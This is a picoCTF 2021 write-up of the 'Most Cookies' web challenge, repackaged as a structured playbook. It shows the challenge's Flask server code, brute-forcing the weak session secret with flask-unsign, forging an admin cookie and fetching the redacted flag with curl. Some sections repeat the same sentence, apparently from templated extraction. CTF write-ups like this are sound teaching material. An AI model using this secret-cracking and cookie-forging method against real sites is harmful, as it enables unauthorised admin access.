# Most Cookies

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F3EE06E842119A79`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2021/Web_Exploitation/Most_Cookies.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2021/Web_Exploitation/Most_Cookies.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/177

## Concept

Challenge link: https://learn.cylabacademy.org/library/177

## Objective

Reproduce the documented solution for Most Cookies and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Analyse the source code
- Analyse the source code (command 2)
- Analyse the source code (command 3)

## Tools

curl, python

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/177

**Expected:** Level: Medium
Points: 150
Tags: picoCTF 2021, Web Exploitation
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: MADSTACKS

Description:
Alright, enough of using my own encryption. 
Flask session cookies should be plenty secure! 

server.py 
http://mercury.picoctf.net:18835/

Hints:
1. How secure is a flask cookie?

### exploitation: Analyse the source code

Let's start by analysing the server source code We can see that the secret key is chosen randomly from one of the cookie names And we want the very_auth value to be set to admin to get the flag

```python
from flask import Flask, render_template, request, url_for, redirect, make_response, flash, session
import random
app = Flask(__name__)
flag_value = open("./flag").read().rstrip()
title = "Most Cookies"
cookie_names = ["snickerdoodle", "chocolate chip", "oatmeal raisin", "gingersnap", "shortbread", "peanut butter", "whoopie pie", "sugar", "molasses", "kiss", "biscotti", "butter", "spritz", "snowball", "drop", "thumbprint", "pinwheel", "wafer", "macaroon", "fortune", "crinkle", "icebox", "gingerbread", "tassie", "lebkuchen", "macaron", "black and white", "white chocolate macadamia"]
app.secret_key = random.choice(cookie_names)

@app.route("/")
def main():
    if session.get("very_auth"):
        check = session["very_auth"]
        if check == "blank":
            return render_template("index.html", title=title)
        else:
            return make_response(redirect("/display"))
    else:
        resp = make_response(redirect("/"))
        session["very_auth"] = "blank"
        return resp

@app.route("/search", methods=["GET", "POST"])
def search():
    if "name" in request.form and request.form["name"] in cookie_names:
        resp = make_response(redirect("/display"))
        session["very_auth"] = request.form["name"]
        return resp
    else:
        message = "That doesn't appear to be a valid cookie."
        category = "danger"
        flash(message, category)
        resp = make_response(redirect("/"))
        session["very_auth"] = "blank"
        return resp

@app.route("/reset")
def reset():
    resp = make_response(redirect("/"))
    session.pop("very_auth", None)
    return resp

@app.route("/display", methods=["GET"])
def flag():
    if session.get("very_auth"):
        check = session["very_auth"]
        if check == "admin":
            resp = make_response(render_template("flag.html", value=flag_value, title=title))
            return resp
        flash("That is a cookie! Not very special though...", "success")
        return render_template("not-flag.html", title=title, cookie_name=session["very_auth"])
    else:
        resp = make_response(redirect("/"))
        session["very_auth"] = "blank"
        return resp

if __name__ == "__main__":
    app.run()
```

### exploitation: Analyse the source code (command 2)

Let's start by analysing the server source code We can see that the secret key is chosen randomly from one of the cookie names And we want the very_auth value to be set to admin to get the flag

```python
cookie_names = ["snickerdoodle", "chocolate chip", "oatmeal raisin", "gingersnap", "shortbread", "peanut butter", "whoopie pie", "sugar", "molasses", "kiss", "biscotti", "butter", "spritz", "snowball", "drop", "thumbprint", "pinwheel", "wafer", "macaroon", "fortune", "crinkle", "icebox", "gingerbread", "tassie", "lebkuchen", "macaron", "black and white", "white chocolate macadamia"]
app.secret_key = random.choice(cookie_names)
```

### exploitation: Analyse the source code (command 3)

Let's start by analysing the server source code We can see that the secret key is chosen randomly from one of the cookie names And we want the very_auth value to be set to admin to get the flag

```python
check = session["very_auth"]
        if check == "admin":
            resp = make_response(render_template("flag.html", value=flag_value, title=title))
            return resp
```

### analysis: Create a cookie wordlist

To get the secret key we need to create a wordlist with all the cookie names. We use some command-line kung-fu to do this

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Most_Cookies]
└─$ cat server.py | grep cookie_names | head -n 1 | cut -d '[' -f 2 | sed 's/", "/\n/g' | tr -d '"]'
snickerdoodle
chocolate chip
oatmeal raisin
gingersnap
shortbread
peanut butter
whoopie pie
sugar
molasses
kiss
biscotti
butter
spritz
snowball
drop
thumbprint
pinwheel
wafer
macaroon
fortune
crinkle
icebox
gingerbread
tassie
lebkuchen
macaron
black and white
white chocolate macadamia

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Most_Cookies]
└─$ cat server.py | grep cookie_names | head -n 1 | cut -d '[' -f 2 | sed 's/", "/\n/g' | tr -d '"]' > cookies_wordlist.txt
```

### analysis: Get the secret key

We will use the flask-unsign tool to get the secret key So the secret key is fortune.

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Most_Cookies]
└─$ ~/python_venvs/flask-unsign/bin/flask-unsign --unsign --server 'http://mercury.picoctf.net:18835/' --wordlist cookies_wordlist.txt
[*] Server returned HTTP 302 (FOUND)
[+] Successfully obtained session cookie: eyJ2ZXJ5X2F1dGgiOiJibGFuayJ9.ZSv2EQ.LJQ2BhAgtiyRAhfIe8WV6U12bmc
[*] Session decodes to: {'very_auth': 'blank'}
[*] Starting brute-forcer with 8 threads..
[+] Found secret key after 28 attemptscadamia
'fortune'

### analysis: Forge a flask session cookie

Now we can forge a flask session cookie with the value of admin

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Most_Cookies]
└─$ ~/python_venvs/flask-unsign/bin/flask-unsign --sign --cookie "{'very_auth': 'admin'}" --secret fortune
eyJ2ZXJ5X2F1dGgiOiJhZG1pbiJ9.ZSv3cQ.7JuXHXOl4eRVjuxwC-TyLsKtTJk
```

### flag_recovery: Get the flag

Finally we can use curl and grep to get the flag For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2021/Web_Exploitation/Most_Cookies]
└─$ curl -s --cookie "session=eyJ2ZXJ5X2F1dGgiOiJhZG1pbiJ9.ZSv3cQ.7JuXHXOl4eRVjuxwC-TyLsKtTJk" http://mercury.picoctf.net:18835/display | grep -oE '<REDACTED_FLAG>'
<REDACTED_FLAG>
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2021/Web_Exploitation/Most_Cookies.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2021/Web_Exploitation/Most_Cookies.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
